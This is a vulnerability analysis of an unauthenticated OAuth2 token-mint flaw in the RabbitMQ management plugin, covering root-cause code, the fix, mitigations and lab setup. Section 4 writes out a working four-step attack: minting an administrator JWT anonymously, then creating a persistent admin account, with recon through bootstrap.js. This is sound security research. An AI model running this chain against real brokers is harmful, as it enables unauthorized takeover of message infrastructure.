# RabbitMQ Management OAuth2 Token Proxy — Unauthenticated Token Mint: Vulnerability Analysis

> English ｜ **[简体中文](VULN_ANALYSIS.md)**

**GHSA-cfvg-5q96-8mhm** (CVE not assigned). Every technical claim in this document is backed by evidence in this repository; citations use the form `file path | key line`. The Chinese counterpart is `VULN_ANALYSIS.md` (equivalent content; in case of divergence the Chinese version is authoritative).

## 1. Overview

| Item | Value |
|---|---|
| Name | Unauthenticated token mint via the RabbitMQ management plugin's OAuth2 token proxy (authentication bypass) |
| Advisory | GHSA-cfvg-5q96-8mhm (full text archived at `lanes/G1-B/repo_advisories.json`) |
| CVE | Not assigned (empty as of 2026-12-02) |
| Published | 2026-11-27T07:04:01Z |
| Severity | Critical — CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (9.8), CWE-306 (Missing Authentication for Critical Function) |
| Affected versions | 4.4.0; 4.3.3–4.3.7; 4.2.9–4.2.12 (provided the deployment matches the "affected configuration" shape, see §2/§7) |
| Fixed versions | 4.4.1 / 4.3.8 / 4.2.13 (PR #17937) |
| Attack entry point | `POST /js/oidc-oauth/token-endpoint/<resource-server-id>` (management port, reachable anonymously) |
| Impact | An unauthenticated remote attacker has the broker mint a JWT from the IdP under the broker's own confidential client identity; the JWT carries administrator on the management API and can be used to persist an account, fully taking over the management plane |

Deliverables in this repo: `delivery/poc.py` (single-file stdlib PoC, four-step chain), `delivery/attack.pcap` (40-packet full attack chain), `delivery/r6-response-excerpts.md` (byte-for-byte raw responses of the five-row fixed-vs-vulnerable comparison), and this document.

## 2. Background: the documented OAuth2 SSO configuration shape

The management plugin officially supports delegating management-UI login to an external OAuth2/OIDC provider (Keycloak, etc.). The documented configuration shape (ini keys, values per deployment):

```ini
management.oauth_enabled = true
management.oauth_client_id  = <id of the confidential client>
management.oauth_client_secret = <secret of the confidential client>
management.oauth_provider_url = <IdP issuer>
management.oauth_resource_servers.1.id = rabbitmq
management.oauth_resource_servers.1.oauth_provider_url = <IdP issuer>
auth_backends.1 = rabbit_auth_backend_oauth2
```

Actual lab configuration in this repo: `lanes/G1-A/rabbitmq.conf | lines 14-21`.

**The confidential-client shape is the key**: the secret lives only on the broker side and never reaches the browser. For that reason the management plugin ships a token proxy endpoint — the UI login flow sends its token exchange to the broker first, and the broker appends its own secret before forwarding to the IdP. The design intent is "complete client authentication on behalf of a user who already went through the authorization-code flow".

The advisory is explicit: the affected configuration is exactly this documented shape, with no operator misconfiguration involved (`lanes/G1-B/repo_advisories.json | "the affected setup is the documented one"`).

## 3. Root cause

### 3.1 Route registered without an authentication context

Advisory source location: `deps/rabbitmq_management/src/rabbit_mgmt_dispatcher.erl:52-55` — the token-endpoint route is registered without an authentication context; the `rabbit_mgmt_oauth_token_proxy` module **does not implement** the `is_authorized/3` callback that every authenticated management resource implements, so it is reachable anonymously (`lanes/G1-B/repo_advisories.json | "Incriminated source code"` section). Behavioral proof: the same request with no credentials at all returns `200` (§4 step 1, ROW1).

### 3.2 Unauthenticated request body read and relay (v4.4.0 source; local copy `lanes/G1-B/token_proxy_4.4.0.erl`)

- `handle_token/2` (lines 88-101): accepts POST only (other methods get `405 Allow: POST`, lines 99-100); takes the resource server id from the route binding and proceeds to forwarding if `resolve/1` succeeds.
- `forward_token_request/5` (lines 103-121): resolves the real token endpoint from the IdP discovery metadata → `cowboy_req:read_urlencoded_body/1` reads the **unauthenticated** request's form body → `inject_client_secret/2` → POST to the IdP → returns the IdP response (the `access_token` JSON) **verbatim to the anonymous caller** (`reply_json(Status, ...)` passes the status code through too, lines 108-111). There is no grant-type filtering anywhere in the path.

### 3.3 `inject_client_secret/2`: the broker supplies the secret (lines 125-131, comment at 123-124)

```erlang
inject_client_secret(Params, Secret) ->
    case lists:keymember(<<"client_secret">>, 1, Params) of
        true -> Params;
        false -> Params ++ [{<<"client_secret">>, Secret}]
    end.
```

When the caller does not supply `client_secret`, the broker-configured `management.oauth_client_secret` is appended; every other form parameter (**including `scope`**) is relayed verbatim. Note that **`client_id` is NOT injected**: it must be supplied explicitly by the caller (ledger F15; test harness `lanes/G1-B/token_proxy_http_SUITE_4.4.0.erl | lines 275-276 token_path/1`).

**client_id / secret pairing semantics** (verified, ledger F21): the injected secret is the one the broker stores for *its own configured client*, while `client_id` is relayed as-is; the two are paired and validated on the IdP side. The client_id must therefore be exactly the client whose secret the broker holds — an arbitrary client_id fails that pairing and the IdP answers `401 {"error":"invalid_client","error_description":"Invalid client or Invalid client credentials"}` (IdP error body relayed through the proxy). "Any client_id works" is a misconception.

### 3.4 `resolve/1`: deployments without a secret are not attackable (lines 149-176)

`resolve/1` only serves resource servers **configured with a secret**: `build(_Id, undefined, _) -> {error, no_client_secret}` (lines 175-176), and the proxy replies 404. This explains why "the official OAuth2 tutorial configuration as-is is not vulnerable" — the tutorial's `conf/keycloak/rabbitmq.conf` sets no `management.oauth_client_secret` (`lanes/G1-B/notes.md | tutorial config section`), so it is outside the affected configuration shape; using it as a target yields a false negative.

### 3.5 Abuse semantics of the OAuth2 client_credentials grant

`grant_type=client_credentials` means "the client exchanges its own credentials for a token about itself". The broker is a confidential client — **it does hold credentials** — so the proxy completes client authentication on behalf of any anonymous network peer. What the IdP sees is a perfectly legitimate service-account mint for the broker's client, and the resulting JWT ends up in the attacker's hands. The `password` grant triggers the same way (advisory; both are rejected by the fix).

The scope of the minted token is determined by the IdP-side client configuration: Keycloak automatically lists the client's defaultClientScopes in the JWT scope claim (the reference configuration includes `rabbitmq.tag:administrator`, `lanes/G1-B/notes.md | test-realm.json section`). The attacker can also try to relay a `scope` parameter to escalate (advisory/Upwind claim; not separately tested in this repo — in this lab the admin scope is already carried automatically via defaultClientScopes, see §4 step 1).

**Cross-listener surface** (claimed by the advisory, not tested in this repo — see README honesty boundary): `deps/rabbit_auth_backend_oauth2/src/rabbit_auth_backend_oauth2.erl:433-442` reads the token from the SASL PLAIN password position; audience validation only resolves a resource server and is not bound to the listening plane, so the same JWT is also accepted by the AMQP 0-9-1 listener.

### 3.6 Reconnaissance: where the parameters come from in a real environment

- **F20**: anonymous `GET /js/oidc-oauth/bootstrap.js` — the management UI's SSO bootstrap file is rendered dynamically server-side; `set_oauth_settings({...})` contains, in cleartext, the `oauth_client_id`, the resource server id (the token-endpoint path segment), `oauth_provider_url`, `oauth_scopes` and `use_token_endpoint_proxy`. **One request yields every parameter the attack needs**; `use_token_endpoint_proxy: true` is itself a fingerprint of the confidential-proxy shape (i.e. the affected configuration) (verified by curl against the lab, ledger F20).
- **F22**: `GET /api/auth` is 404 not_found on 4.4.0 (a legacy UAA-era endpoint) and is **not** a recon channel on 4.4.0.
- The client_id also appears in the UI bootstrap / OIDC redirect (`lanes/G1-B/notes.md | source analysis section`).
- **This reconnaissance is built into the delivered PoC**: when `--rs-id`/`--client-id` are omitted, `delivery/poc.py` first anonymously fetches bootstrap.js and parses `set_oauth_settings({...})` (preferring the resource server with `use_token_endpoint_proxy:true`), then uses the resolved rs-id/client-id directly; explicit flags override auto-discovery, and on discovery failure the documented defaults are used.

## 4. Exploit chain (four steps, as tested in this repo)

Environment: rabbitmq:4.4.0-management + Keycloak 26 (TLS); realm client `my_spa_client` (confidential, serviceAccountsEnabled, aud mapper→rabbitmq, defaultClientScopes include `rabbitmq.tag:administrator`).

### Step 1 — mint a token without any credentials

```
POST /js/oidc-oauth/token-endpoint/rabbitmq HTTP/1.1
Content-Type: application/x-www-form-urlencoded

grant_type=client_credentials&client_id=my_spa_client
```

No Authorization header, no client_secret in the body. Response `200` (`delivery/r6-response-excerpts.md | ROW1: HTTP:200`):

```json
{"access_token":"eyJ...<three-segment JWT>...","expires_in":3600,"refresh_expires_in":0,
 "token_type":"Bearer","not-before-policy":0,"scope":"rabbitmq.tag:administrator"}
```

Key claims of the JWT payload (ROW1 token decoded): `iss=https://g1a-keycloak:8443/realms/g1a`, `aud=rabbitmq`, `azp=my_spa_client`, `scope=rabbitmq.tag:administrator`; `jti` differs on every mint (repeatable minting).

**How the scope gets in**: the attack request carries no scope. The realm's defaultClientScopes for `my_spa_client` include `rabbitmq.tag:administrator` (clientScope with protocolMappers=null; Keycloak automatically lists granted scopes in the JWT scope claim), and a token minted via client_credentials automatically carries the defaultClientScopes — a natural consequence of the client-scope mechanism, not scope_aliases and not a roles claim (ledger F14).

### Step 2 — the token is administrator on the management API

```
GET /api/whoami
Authorization: Bearer <step-1 JWT>
```

Response 200: `{"name":"<sub>","tags":["administrator"],...}` (`lanes/G1-A/evidence/r5-clean-run.out | STEP2 line`). Validation chain on the broker: IdP JWKS signature verification → `aud=rabbitmq` (written by the realm's aud mapper) → the oauth2 backend maps scope values to tags (with `scope_prefix=rabbitmq.`, `rabbitmq.tag:administrator` → the administrator tag; ledger F14).

### Step 3 — persist an account

```
PUT /api/users/<marker-user>
Authorization: Bearer <step-1 JWT>
Content-Type: application/json

{"password":"<random>","tags":["administrator"]}
```

Response 201 (204 if it already exists). The management-plane takeover is now a persistent account.

### Step 4 — log in as the new account

```
GET /api/whoami
Authorization: Basic <base64(marker-user:pw)>
```

Response 200 with tags containing administrator. Password login works because of `auth_backends.2=internal`: the oauth2 backend comes first, and non-JWT credentials fall through to the internal backend (ledger F18).

### Repeatability and verdicts

- R4, 3/3 consecutive mints: three times 200+JWT with distinct jti values (`lanes/G2-A/evidence/r4-3of3.out | CP1_PASS`).
- 2/2 replays on the retained live environment: `lanes/G2-A/evidence/r7-poc-run1.out`, `r7-poc-run2-capture.out | POC_PASS EXIT:0`.
- PoC script `delivery/poc.py`: four-step machine verdict `STEP 1..4 PASS/FAIL`, final line `POC_PASS`/`POC_FAIL:<step>`, exit code 0/1.

## 5. Fix analysis (PR #17937, shipped in 4.4.1)

`forward_token_request/5` now calls a new `check_grant_type/1` whitelist after reading the body and before relaying (`lanes/G1-B/pr17937.diff | lines 111-118`):

```erlang
check_grant_type(Params) ->
    case [Value || {<<"grant_type">>, Value} <- Params] of
        [<<"authorization_code">>] -> ok;
        [<<"refresh_token">>] -> ok;
        [Value] when is_binary(Value) -> {error, <<"unsupported_grant_type">>};
        _ -> {error, <<"invalid_request">>}
    end.
```

Fix comment, verbatim (`pr17937.diff | lines 108-110`): "This endpoint requires no authentication, so only grants that need a user login at the provider first are relayed. A repeated `grant_type` is refused because the provider may honour another occurrence."

- **The endpoint is kept** (the UI's authorization_code login flow still needs the proxy); the relay scope is narrowed to the two grants that require a user login first.
- Multiple/missing/non-binary `grant_type` → `400 invalid_request` (prevents parameter-repetition injection, the `_` branch at `pr17937.diff | lines 113-118`).
- Side change: body parsing moved to `rabbit_mgmt_util:read_urlencoded_body/1`, catching cowboy parse exits (malformed body → 400) so credentials no longer land in crash logs (`pr17937.diff | rabbit_mgmt_util.erl hunk`).

Fixed-version behavior (tested in this repo against a 4.4.1 comparison container with the same conf / same CA / same IdP):

- Same attack payload → `400 {"error":"unsupported_grant_type"}` — **rejected by the proxy itself**, with no `error_description` in the body, distinguishable from a relayed IdP error body (which has one) (`delivery/r6-response-excerpts.md | ROW5 vs ROW2`).
- authorization_code (fabricated code) relay still works → `400 {"error":"invalid_grant","error_description":"Code not valid"}`, the error coming from the IdP rather than the proxy (`ROW5opt`) — **the fix precisely restricts grants instead of removing the endpoint**.
- Attribution note: relay responsibility for fabricated codes/refresh tokens was triaged separately by the maintainers as provider-side responsibility, and an `iss` assertion is on the backlog; neither is part of this advisory (`repo_advisories.json | "Fix status"` section).

## 6. Five-row attribution comparison (byte-for-byte raw responses in `delivery/r6-response-excerpts.md`)

| # | Request | Version | Measured result | Attribution |
|---|---|---|---|---|
| 1 | `grant_type=client_credentials&client_id=my_spa_client` | 4.4.0 | `200` + three-segment JWT, scope=`rabbitmq.tag:administrator` | Vulnerability confirmed: unauthenticated mint |
| 2 | `grant_type=garbage&client_id=...` | 4.4.0 | `400 {"error":"unsupported_grant_type","error_description":"Unsupported grant_type"}` | 4.4.0 proxy has no grant filter; IdP error body relayed verbatim (the IdP rejects, not the proxy) |
| 3a | Empty body | 4.4.0 | `400 invalid_request "Missing form parameter: grant_type"` | Missing parameter rejected |
| 3b | grant_type only, no client_id | 4.4.0 | `401 invalid_client` | client_id/secret pairing failure (same shape as F21) |
| 4 | `authorization_code` + fabricated code | 4.4.0 | `400 invalid_grant "Code not valid"` (with error_description) | Normal authorization_code relay functional |
| 5 | Same attack payload | 4.4.1 | `400 {"error":"unsupported_grant_type"}` (no error_description) | **Core fix verdict: proxy-level self-rejection** |
| Extra | Row-4 payload | 4.4.1 | `400 invalid_grant` (with error_description) | Whitelist keeps authorization_code relay; fix is precise |

Machine verdict: `lanes/G2-A/evidence/r6-verdict.txt | VERDICT=R6_PASS`.

## 7. Exploit preconditions and mitigations

### Preconditions (four items of the affected configuration; miss one and it does not fire)

1. `rabbitmq_management` + `rabbitmq_auth_backend_oauth2` plugins enabled;
2. management side configured with `oauth_provider_url` / `oauth_client_id` / **`oauth_client_secret`** — the secret is the key to the bug; without it the proxy refuses service with `no_client_secret` (§3.4);
3. the IdP is reachable from the broker, the client allows client_credentials (Keycloak: serviceAccountsEnabled=true), and its defaultClientScopes/granted scopes include a high-privilege tag mapping (e.g. `rabbitmq.tag:administrator`);
4. the management port is network-reachable from the attacker.

How the parameters are satisfied (real-environment recon): one anonymous `GET /js/oidc-oauth/bootstrap.js` yields oauth_client_id / resource server id / oauth_provider_url / oauth_scopes (F20); `/api/auth` is unavailable on 4.4.0 (F22).

### Mitigations

1. Upgrade to 4.4.1 / 4.3.8 / 4.2.13 (PR #17937).
2. If upgrading is impossible: remove `management.oauth_client_secret` (the proxy degrades to refusing service; note this also disables the UI SSO login flows that depend on the proxy), or place the management port behind front-line authentication / network isolation.
3. Rotate the confidential client's secret and assess already-minted tokens: the patch does not revoke JWTs minted before patching (press analysis reminder, `lanes/G1-B/notes.md | articles section`).

## 8. Test environment (the lab shape delivered in this repo)

| Component | Shape |
|---|---|
| broker | `rabbitmq:4.4.0-management`, mgmt 18181→15672, amqp 18182→5672, private docker network |
| IdP | `quay.io/keycloak/keycloak:26.0`, TLS 18183→8443, `start-dev --import-realm`; realm client `my_spa_client` (confidential + serviceAccountsEnabled, aud mapper→rabbitmq, defaultClientScopes include `rabbitmq.tag:administrator`) |
| Fixed comparison | `rabbitmq:4.4.1-management`, 18184→15672, same conf / same CA / same IdP (image tag swapped only) |
| broker config | `lanes/G1-A/rabbitmq.conf | lines 4-21`: oauth2 backend at auth_backends.1, https issuer, the four management-side keys, `auth_backends.2=internal` for the created account's password login |
| TLS | openssl self-signed CA; Keycloak certificate SAN includes the container name; CA mounted into broker trust |

Two configuration pitfalls hit during testing (guaranteed if you copy the tutorial or guess):

1. **No `oauth_provider_id` key on the management-side resource server**: 4.4.0's management OAuth2 only accepts the legacy key `oauth_resource_servers.1.oauth_provider_url`; `oauth_provider_id` is an illegal key and startup refuses it — the management and auth_oauth2 sections have different key shapes and must not be copied from each other (ledger F16).
2. **https issuer is mandatory**: the oauth2 auth backend rejects http issuers; when Keycloak has no fixed hostname its issuer is generated dynamically from the request Host, and discovery validation must be issued from inside the broker container's network (ledger F17; the issuer is hard-written in the conf in the container-network shape, `lanes/G1-A/rabbitmq.conf | line 7`).

Plus the tutorial pitfall: the official rabbitmq-oauth2-tutorial configuration sets no `management.oauth_client_secret`, so the proxy refuses service with `no_client_secret` (404) — that is a configuration outside the affected shape, not "the bug does not fire" (§3.4).

Deployment-value rotation and second live verification (ledger F23): after the main reproduction, and at the operator's request, the deployment values were rotated — resource server id → `corp-rs-01`, OAuth2 client → `sso-web-777`, secret replaced with a fresh random 24-hex value (conf backup `rabbitmq.conf.bak`); the old values `rabbitmq`/`my_spa_client` are no longer valid (the IdP answers `unauthorized_client`). A blind-run then verified: `python3 poc.py -t http://<TARGET>:18181` (no other arguments), with bootstrap.js auto-discovery hitting the rotated values, the whole chain returned `POC_PASS` (JWT `jti=2cf70d6d…`, scope still `rabbitmq.tag:administrator`). This is a second live verification: the attack depends on no known deployment values, only on the affected-configuration shape itself.

UI browser login, measured (ledger F24): with oauth enabled the management UI hides the credential form by default (bootstrap.js renders `"oauth_disable_basic_auth":true`); after explicitly setting `management.oauth_disable_basic_auth = false` and restarting the broker, the login page shows a "Basic Authentication" collapsible panel (it must be expanded). The lab is configured this way, and a browser login with a self-chosen account was measured: login succeeded, entering the administrator panel. Side boundary: when browsing from outside the container network, the SSO button reports "OAuth resource not available. OpenId Discovery endpoint https://g1a-keycloak:8443/... not reachable" — the issuer hostname resolves only inside the container network; password login is unaffected.

Environment retention: per operator instruction the lab (including the 4.4.1 comparison container) is kept live and was not destroyed; R7 was completed as 2/2 full replays on the retained environment (see the README "honesty boundary").

## 9. References

- GitHub repository advisory GHSA-cfvg-5q96-8mhm: <https://github.com/rabbitmq/rabbitmq/security/advisories/GHSA-cfvg-5q96-8mhm> (full text archived at `lanes/G1-B/repo_advisories.json`)
- Fix PR: rabbitmq/rabbitmq#17937 (diff archived at `lanes/G1-B/pr17937.diff`)
- Official OAuth2 tutorial repo (realm/config reference): <https://github.com/rabbitmq/rabbitmq-oauth2-tutorial> (shallow clone at `lanes/G1-B/tutorial-repo/`)
- Upwind analysis (UWV-2026-42655: root-cause location and AMQP-surface conclusion); The Hacker News and other press advisories — notification-level, no new configuration detail; index in `lanes/G1-B/notes.md`
- Evidence index for this repo: ledger `working-memory/rmq-oauth2-token-proxy.md` (LOCK F1–F22 + verdicts), handoffs `working-memory/handoff-G1-A.md`, `working-memory/handoff-G2-A.md`
